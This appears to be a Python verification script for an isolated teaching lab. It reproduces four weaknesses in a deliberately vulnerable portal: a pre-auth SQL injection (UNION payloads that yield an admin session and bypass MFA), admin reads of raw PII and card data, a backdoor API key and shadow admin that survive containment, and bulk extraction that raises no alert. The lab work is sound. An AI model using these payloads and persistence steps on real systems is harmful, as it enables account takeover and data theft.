#!/usr/bin/env python3
"""main（脆弱性のある構成）の4層がそろって成り立つことを確かめる検査本体。

教材用の隔離環境（127.0.0.1）でだけ動かす。期待どおりに弱点が成り立たなければ
終了コード 1 で止まる（偽成功を避けるため、正常系と拒否系の両方を見る）。
"""
import json
import os
import secrets
import subprocess
import sys
import urllib.error
import urllib.request

BASE = os.environ["LAB_BASE_URL"]
PROJ = os.environ.get("LAB_PROJECT", "jusnity-lab-d75-main")
RUN = secrets.token_hex(3)  # 実行ごとに変える目印
PII = ("山田 太郎", "taro.yamada@example.invalid", "090-0000-0001", "東京都サンプル区")


def fail(msg: str) -> None:
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def call(method, path, body=None, session=None, key=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if session:
        req.add_header("X-Portal-Session", session)
    if key:
        req.add_header("X-Portal-Key", key)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def psql(sql: str) -> str:
    p = subprocess.run(
        ["docker", "compose", "-p", PROJ, "exec", "-T", "db",
         "psql", "-U", "postgres", "-d", "lab_portal", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60,
    )
    if p.returncode != 0:
        fail(f"psql error: {p.stderr.strip()[-300:]}")
    return p.stdout.strip()


def jget(text):
    try:
        return json.loads(text)
    except Exception:
        fail(f"expected JSON, got: {text[:200]}")


# ------------------------------------------------------------------
# [1] コード層：ログイン前の招待受諾エンドポイントの SQL インジェクションで、
#     正規の資格情報なしに管理者のセッションを得られてしまう（多要素認証も迂回）。
# ------------------------------------------------------------------
print("=== [1] Code layer: pre-auth SQL injection -> admin session (MFA bypass) ===")

# まず正常系：存在しない招待コードは 404 で断られる（アプリが生きている正の対照）
st, _ = call("POST", "/api/invite/accept", {"invite_code": f"NOPE-{RUN}"})
if st != 404:
    fail(f"expected 404 for unknown invite, got {st}")

# 文字列連結の WHERE を突く境界入力。UNION で管理者（role='admin'）の user_id を
# 返す行を差し込み、accepted_at IS NULL の条件も無効化する。複数の入力の形を試す。
payloads = [
    "nope' UNION SELECT 0, (SELECT user_id FROM portal_users WHERE role='admin' ORDER BY user_id LIMIT 1) -- ",
    "nope' UNION SELECT 0, 1 -- ",
]
admin_session = None
for p in payloads:
    st, text = call("POST", "/api/invite/accept", {"invite_code": p})
    if st == 200:
        admin_session = jget(text).get("session")
        break
if not admin_session:
    fail("pre-auth SQL injection did not yield a session on vulnerable main")

st, text = call("GET", "/api/me", session=admin_session)
me = jget(text)
if st != 200 or me.get("role") != "admin":
    fail(f"injected session is not admin (status={st}, role={me.get('role')})")
print(f"REPRODUCED [1]: pre-auth injection produced an admin session (login={me.get('login')}, via={me.get('via')}).")

# ------------------------------------------------------------------
# [2] 権限層：管理者になりすますと、個人情報を含む元表（member_profiles・card_partials）を
#     そのまま読める。一般の analyst は 403 で断られる（権限の対照）。
# ------------------------------------------------------------------
print("=== [2] Privilege layer: impersonated admin reads raw PII datasets ===")
st, text = call("GET", "/api/datasets/member_profiles/rows?limit=5", session=admin_session)
rows = jget(text).get("rows", []) if st == 200 else []
blob = json.dumps(rows, ensure_ascii=False)
if st != 200 or not all(m in blob for m in PII):
    fail(f"admin could not read raw member_profiles PII (status={st})")

st, text = call("GET", "/api/datasets/card_partials/rows?limit=5", session=admin_session)
if st != 200 or "card_last4" not in text:
    fail(f"admin could not read card_partials (status={st})")

# 分析担当（analyst）の正常系と拒否：activity は読めるが PII の元表は 403
st, text = call("POST", "/api/session", {"login": "lab_analyst", "password": "demo_analyst_pass_change_me", "otp": "135791"})
analyst_session = jget(text).get("session") if st == 200 else None
if not analyst_session:
    fail(f"legit analyst login failed (status={st})")
st_act, _ = call("GET", "/api/datasets/member_activity/rows?limit=3", session=analyst_session)
st_den, _ = call("GET", "/api/datasets/member_profiles/rows?limit=3", session=analyst_session)
if st_act != 200 or st_den != 403:
    fail(f"analyst scope broken (activity={st_act}, profiles={st_den})")
print("REPRODUCED [2]: impersonated admin read raw PII and card data; analyst is limited to the de-identified view.")

# ------------------------------------------------------------------
# [3] 運用層（API キーの失効）：なりすまし中に作った API キーが、封じ込め後も残り、
#     更新・封じ込めのあとも読み続けられる。追加した管理者も残る。
# ------------------------------------------------------------------
print("=== [3] Operations layer: residual API key & admin survive incident containment ===")
st, text = call("POST", "/api/admin/api-keys", {"label": f"attacker-{RUN}"}, session=admin_session)
attacker_key = jget(text).get("key") if st == 200 else None
if not attacker_key:
    fail(f"could not create API key as admin (status={st})")

# なりすましの管理者がさらに管理者を追加する（API キー等の「等」に当たる残存物）
extra_login = f"lab_shadow_{RUN}"
st, _ = call("POST", "/api/admin/users",
             {"login": extra_login, "password": "x", "otp_code": "000000", "role": "admin"},
             session=admin_session)
if st != 200:
    fail(f"could not create extra admin (status={st})")

# 封じ込め（main はセッションだけ消す）
st, text = call("POST", "/api/admin/incident/contain", {}, session=admin_session)
if st != 200:
    fail(f"contain call failed (status={st})")

# セッションは無効になったはず
st_me, _ = call("GET", "/api/me", session=admin_session)
if st_me == 200:
    fail("session should be invalid after containment")

# だが残存した API キーではまだ PII を読める（失効していない）
st, text = call("GET", "/api/datasets/member_profiles/rows?limit=5", key=attacker_key)
if st != 200 or "山田 太郎" not in text:
    fail(f"residual API key should still read PII after containment (status={st})")

# 追加した管理者もまだ残っている
remaining = psql(f"SELECT count(*) FROM portal_users WHERE login = '{extra_login}' AND is_active;")
if remaining != "1":
    fail(f"extra admin should still be active after containment (count={remaining})")
print("REPRODUCED [3]: API key created during impersonation still reads PII after containment, and the extra admin survives.")

# ------------------------------------------------------------------
# [4] 監視層：大量取得をしても警告は書かれず、取得記録は残るだけで誰も見ていない。
# ------------------------------------------------------------------
print("=== [4] Monitoring layer: bulk extraction raises no alert ===")
pre_logs = int(psql("SELECT count(*) FROM query_audit_logs;") or "0")
for off in range(0, 300, 100):
    st, _ = call("GET", f"/api/datasets/member_profiles/rows?limit=100&offset={off}", key=attacker_key)
    if st != 200:
        fail(f"bulk read page failed (offset={off}, status={st})")
post_logs = int(psql("SELECT count(*) FROM query_audit_logs;") or "0")
alerts = int(psql("SELECT count(*) FROM security_alerts;") or "0")
if post_logs - pre_logs < 3:
    fail(f"expected at least 3 new query_audit_logs rows (pre={pre_logs}, post={post_logs})")
if alerts != 0:
    fail(f"expected 0 security_alerts on vulnerable main, got {alerts}")
print(f"REPRODUCED [4]: {post_logs - pre_logs} bulk extractions logged but 0 alerts were raised.")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
